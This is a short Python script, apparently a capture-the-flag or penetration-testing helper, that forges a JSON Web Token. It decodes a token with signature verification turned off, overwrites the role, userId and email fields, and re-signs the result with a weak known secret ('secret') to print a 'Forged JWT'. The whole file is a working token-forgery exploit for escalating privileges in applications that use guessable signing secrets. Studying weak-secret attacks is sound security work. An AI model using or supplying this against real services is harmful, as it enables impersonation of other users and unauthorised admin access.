import jwt

secret = "secret"
original_token = "jwt_token"

# what you want to modify:
new_fields = {
    "role": "smth",
    "userId": 1,
    "email": "smth"
}

# decode no need for verification
payload = jwt.decode(original_token, options={"verify_signature": False}, algorithms=["HS256"])
print("Original payload:", payload)

# update fields
payload.update(new_fields)

# re-sign the token
header = {"typ": "JWT", "alg": "HS256"}
forged_token = jwt.encode(payload, secret, algorithm="HS256", headers=header)

print("\nForged JWT:")
print(forged_token)
